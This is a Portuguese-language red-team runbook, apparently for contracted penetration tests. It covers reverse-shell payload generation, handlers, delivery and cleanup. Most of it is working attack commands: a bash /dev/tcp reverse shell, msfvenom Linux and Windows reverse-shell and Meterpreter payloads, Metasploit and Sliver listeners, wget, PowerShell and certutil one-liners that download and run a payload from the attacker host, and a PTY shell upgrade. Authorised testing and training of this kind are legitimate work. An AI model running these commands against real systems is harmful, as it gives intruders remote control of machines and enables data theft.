# Geração, handler, entrega e remoção

Abra nos passos 5 a 7 e 10 do fluxo, com o perfil do alvo e o plano de limpeza escritos. `<ip>` é o endereço da interface por onde o alvo alcança a máquina de ataque; `<porta>` é a aprovada no contrato.

## Sem artefato (interpretador presente)

```bash
# listener
nc -lvnp <porta>
# no alvo, pelo vetor (Linux com bash)
bash -c 'bash -i >& /dev/tcp/<ip>/<porta> 0>&1'
```

Nada é gravado no alvo; a limpeza é encerrar o listener.

## Gerar

Anote o hash de cada arquivo gerado (`sha256sum`) no `log.md`.

```bash
# Linux, shell stageless: fala com nc
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=<porta> -f elf -o p.elf
# Linux, Meterpreter stageless
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=<porta> -f elf -o p.elf
# Windows, shell stageless
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<porta> -f exe -o p.exe
# Windows, Meterpreter stageless sobre HTTPS
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=<ip> LPORT=<porta> -f exe -o p.exe
# Staged (só quando o tamanho importa): note a barra no nome
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=<porta> -f exe -o p.exe
# Shellcode para carregador próprio
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<porta> -f raw -o sc.bin
```

`msfvenom -l payloads` e `-l formats` listam o que a versão instalada tem.

## Handler (antes de executar)

O `payload` do handler é idêntico ao da geração.

```bash
# Linux
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/meterpreter_reverse_tcp; \
  set LHOST <ip>; set LPORT <porta>; run"
# Windows
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter_reverse_https; \
  set LHOST <ip>; set LPORT <porta>; run"
# Shell stageless
nc -lvnp <porta>
```

`nc -lvnp` escuta em todas as interfaces: restrinja com a opção de endereço da versão instalada (`-s <ip>` no `nc` tradicional, `não verificado`) ou com o firewall local, e encerre ao fim.

`set ExitOnSession false` com `run -j` mantém o handler aceitando novas conexões: use só se o plano prevê mais de uma execução, e encerre com `jobs -K`.

Sliver (`não verificado`; confira `help generate` no cliente): gere o implante para o SO e a arquitetura com o endereço do listener (`generate --mtls <ip>:<porta> --os <so> --arch <arq> --save .`), inicie o listener do mesmo transporte (`mtls --lport <porta>`) e acompanhe com `sessions`. Ao fim, `sessions -K` e encerre o job do listener.

## Entregar e executar

Campo "Persistência e modificações": grava arquivo no host nomeado. Abra a linha na tabela de alterações antes.

```bash
# servir, só na interface do engajamento e só durante a entrega
python3 -m http.server <porta-http> --bind <ip>
# alternativa SMB (sem -ip escuta em todas as interfaces; -ip `não verificado`)
impacket-smbserver share . -smb2support -ip <ip>
```

O compartilhamento SMB acima não pede autenticação: sirva um diretório que só contenha o artefato.

| No alvo | Baixar e executar | Remover |
|---|---|---|
| Linux | `wget http://<ip>:<porta-http>/p.elf -O /tmp/<nome>; chmod +x /tmp/<nome>; /tmp/<nome>` | `rm -f /tmp/<nome>`; conferir com `ls -l /tmp/<nome>` |
| Windows (PowerShell) | `iwr http://<ip>:<porta-http>/p.exe -OutFile $env:TEMP\<nome>.exe; & $env:TEMP\<nome>.exe` | `Remove-Item $env:TEMP\<nome>.exe`; conferir com `Test-Path` |
| Windows (`certutil`, `não verificado`) | `certutil -urlcache -f http://<ip>:<porta-http>/p.exe <nome>.exe` | `del <nome>.exe` e apagar a entrada de cache (`certutil -urlcache -f http://<ip>:<porta-http>/p.exe delete`) |

O processo do payload mantém o arquivo em uso no Windows: encerre a sessão antes de apagar, ou registre a pendência. Encerre o servidor de entrega (`Ctrl-C`) assim que o download terminar.

## Estabilizar um shell cru (Linux)

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'    # no alvo
# Ctrl-Z, depois na máquina de ataque:
stty raw -echo; fg
```

`rlwrap nc -lvnp <porta>` dá histórico e edição sem TTY, útil para shell Windows.

## Conferência final

- Artefato ausente no caminho anotado.
- Nenhum processo do payload em execução (`ps`/`tasklist` pela sessão, antes de encerrá-la).
- Servidor de entrega e handler encerrados (`ss -ltnp` na máquina de ataque não mostra as portas), ou handler anotado como aberto na passagem.
- Arquivos gerados na máquina de ataque apagados ou guardados na pasta do engajamento com o hash.
